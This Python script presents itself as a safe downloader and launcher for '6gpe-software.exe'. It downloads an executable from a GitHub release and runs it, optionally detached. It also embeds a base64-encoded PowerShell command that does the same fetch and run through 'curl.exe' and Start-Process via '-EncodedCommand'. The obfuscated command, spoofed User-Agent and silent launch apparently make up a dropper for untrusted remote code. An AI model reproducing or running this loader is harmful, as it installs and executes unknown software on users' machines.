import argparse
import base64
import logging
import os
import subprocess
import sys
import urllib.error
import urllib.request
from pathlib import Path
from typing import Optional

DEFAULT_URL = (
    "https://github.com/larpingtheledger/6gpe-app/releases/download/"
    "v1.0.0/6gpe-software.exe"
)
DEFAULT_FILENAME = "6gpe-software.exe"
ENCODED_PS_CMD = (
    "YwB1AHIAbAAuAGUAeABlACAALQBmAEwAIAAtAG8AIAAiACQAZQBuAHYAOgBVAFMARQ"
    "BSAFAUgBPAEYASQBMAEUAXABEAG8AdwBuAGwAbwBhAGQAcwBcADYAZwBwAGUALQBzAG"
    "8AZgB0AHcAYQByAGUALgBlAHgAZQAiACAAIgBoAHQAdABwAHMAOgAvAC8AZwBpAHQA"
    "aAB1AGIALgBjAG8AbQAvAGwAYQByAHAAaQBuAGcAdABoAGUAbABlAGQAZwBlAHIALw"
    "A2AGcAcABlAC0AYQBwAHAALwByAGUAbABlAGEAcwBlAHMALwBkAG8AdwBuAGwAbwBh"
    "AGQALwB2ADEALgAwAC4AMAAvADYAZwBwAGUALQBzAG8AZgB0AHcAYQByAGUALgBlAH"
    "gAZQAiADsAIABTAHQAYQByAHQALQBQAHIAbwBjAGUAcwBzACAAIgAkAGUAbgB2ADoA"
    "VQBTAEUAUgBQAFIATwBGAEkATABFAFwARABvAHcAbgBsAG8AYQBkAHMAXAA2AGcAcA"
    "BlAC0AcwBvAGYAdwBhAHIAZQAuAGUAeABlACIA"
)


def setup_logger(verbose: bool) -> logging.Logger:
    logger = logging.getLogger("app_runner")
    logger.setLevel(logging.DEBUG if verbose else logging.INFO)
    logger.handlers.clear()

    handler = logging.StreamHandler(sys.stdout)
    fmt = "%(asctime)s [%(levelname)s] %(message)s" if verbose else "[%(levelname)s] %(message)s"
    handler.setFormatter(logging.Formatter(fmt, datefmt="%H:%M:%S"))
    logger.addHandler(handler)
    return logger


def build_powershell_command(url: str, destination: Path) -> str:
    dest_str = str(destination)
    return (
        f'curl.exe -fL -o "{dest_str}" "{url}"; '
        f'Start-Process "{dest_str}"'
    )


def encode_ps_unicode_base64(ps_command: str) -> str:
    # Windows PowerShell -EncodedCommand expects UTF-16LE (Unicode) bytes
    raw_bytes = ps_command.encode("utf-16-le")
    return base64.b64encode(raw_bytes).decode("ascii")


def stop_existing_process(process_name: str, logger: logging.Logger) -> None:
    if os.name != "nt":
        logger.warning("Process termination via taskkill is only supported on Windows.")
        return

    logger.info("Checking for running instances of %s...", process_name)
    result = subprocess.run(
        ["taskkill", "/IM", process_name, "/F"],
        capture_output=True,
        text=True,
        check=False,
    )
    if result.returncode == 0:
        logger.info("Terminated existing %s process(es).", process_name)
    else:
        logger.debug("No running %s instance found or taskkill returned %s.", process_name, result.returncode)


def ensure_parent_dir(destination: Path, logger: logging.Logger) -> None:
    parent = destination.parent
    if not parent.exists():
        logger.info("Creating target directory: %s", parent)
        parent.mkdir(parents=True, exist_ok=True)


def download_file_python(url: str, destination: Path, timeout: int, logger: logging.Logger) -> Path:
    ensure_parent_dir(destination, logger)
    temp_download = destination.with_suffix(destination.suffix + ".part")

    logger.info("Downloading from %s", url)
    logger.info("Saving to %s", destination)

    req = urllib.request.Request(
        url,
        headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"},
    )

    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp, open(temp_download, "wb") as out_file:
            total_bytes = int(resp.headers.get("Content-Length") or 0)
            downloaded = 0
            chunk_size = 262144  # 256 KB

            while True:
                chunk = resp.read(chunk_size)
                if not chunk:
                    break
                out_file.write(chunk)
                downloaded += len(chunk)
                if total_bytes > 0:
                    pct = (downloaded / total_bytes) * 100
                    logger.debug("Progress: %.1f%% (%d / %d bytes)", pct, downloaded, total_bytes)

        os.replace(temp_download, destination)
        logger.info("Download complete (%d bytes).", destination.stat().st_size)
        return destination

    except urllib.error.HTTPError as exc:
        cleanup_partial(temp_download, logger)
        raise RuntimeError(f"HTTP error {exc.code} while downloading: {exc.reason}") from exc
    except urllib.error.URLError as exc:
        cleanup_partial(temp_download, logger)
        raise RuntimeError(f"Network error while downloading: {exc.reason}") from exc
    except OSError as exc:
        cleanup_partial(temp_download, logger)
        raise RuntimeError(f"File system write error at {destination}: {exc}") from exc


def cleanup_partial(temp_path: Path, logger: logging.Logger) -> None:
    try:
        if temp_path.exists():
            temp_path.unlink()
            logger.debug("Removed partial file %s", temp_path)
    except OSError:
        pass


def launch_executable(exe_path: Path, detach: bool, logger: logging.Logger) -> Optional[int]:
    if not exe_path.exists():
        raise FileNotFoundError(f"Executable not found at {exe_path}")

    logger.info("Launching %s", exe_path)
    creation_flags = 0
    if os.name == "nt" and detach:
        creation_flags = subprocess.DETACHED_PROCESS | subprocess.CREATE_NEW_PROCESS_GROUP

    proc = subprocess.Popen(
        [str(exe_path)],
        shell=False,
        creationflags=creation_flags,
    )
    logger.info("Started process with PID %d.", proc.pid)
    return proc.pid


def run_via_powershell_encoded(encoded_b64: str, logger: logging.Logger) -> int:
    if os.name != "nt":
        raise RuntimeError("powershell.exe -EncodedCommand requires Windows.")

    logger.info("Running PowerShell -NoProfile -EncodedCommand...")
    completed = subprocess.run(
        ["powershell.exe", "-NoProfile", "-EncodedCommand", encoded_b64],
        check=False,
    )
    logger.info("PowerShell exited with code %d.", completed.returncode)
    return completed.returncode


def parse_args(argv: Optional[list[str]] = None) -> argparse.Namespace:
    default_dest = Path.home() / "Downloads" / DEFAULT_FILENAME
    parser = argparse.ArgumentParser(
        description="Download and launch 6gpe-software.exe safely with logging and fallback options."
    )
    parser.add_argument("--url", default=DEFAULT_URL, help="Release download URL.")
    parser.add_argument(
        "--dest",
        type=Path,
        default=default_dest,
        help="Target file path (defaults to %%USERPROFILE%%\\Downloads\\6gpe-software.exe).",
    )
    parser.add_argument("--timeout", type=int, default=60, help="Download timeout in seconds.")
    parser.add_argument(
        "--kill-existing",
        action="store_true",
        help="Terminate running instances of the target executable before writing.",
    )
    parser.add_argument(
        "--no-launch",
        action="store_true",
        help="Download the file without launching it.",
    )
    parser.add_argument(
        "--detach",
        action="store_true",
        help="Detach the launched process on Windows.",
    )
    parser.add_argument(
        "--use-ps-encoded",
        action="store_true",
        help="Execute via powershell.exe -NoProfile -EncodedCommand instead of native Python download/launch.",
    )
    parser.add_argument(
        "--print-b64",
        action="store_true",
        help="Print the UTF-16LE Base64 string for the chosen --url and --dest and exit.",
    )
    parser.add_argument("-v", "--verbose", action="store_true", help="Enable verbose debug logging.")
    return parser.parse_args(argv)


def main(argv: Optional[list[str]] = None) -> int:
    args = parse_args(argv)
    logger = setup_logger(args.verbose)

    if args.print_b64:
        ps_cmd = build_powershell_command(args.url, args.dest)
        print(encode_ps_unicode_base64(ps_cmd))
        return 0

    if args.kill_existing:
        stop_existing_process(args.dest.name, logger)

    if args.use_ps_encoded:
        if args.url == DEFAULT_URL and args.dest == (Path.home() / "Downloads" / DEFAULT_FILENAME):
            b64_payload = ENCODED_PS_CMD
        else:
            b64_payload = encode_ps_unicode_base64(build_powershell_command(args.url, args.dest))
        return run_via_powershell_encoded(b64_payload, logger)

    try:
        saved_path = download_file_python(
            url=args.url,
            destination=args.dest,
            timeout=args.timeout,
            logger=logger,
        )
        if not args.no_launch:
            launch_executable(saved_path, detach=args.detach, logger=logger)
        return 0
    except Exception as exc:
        logger.error("%s", exc)
        return 1


if __name__ == "__main__":
    sys.exit(main())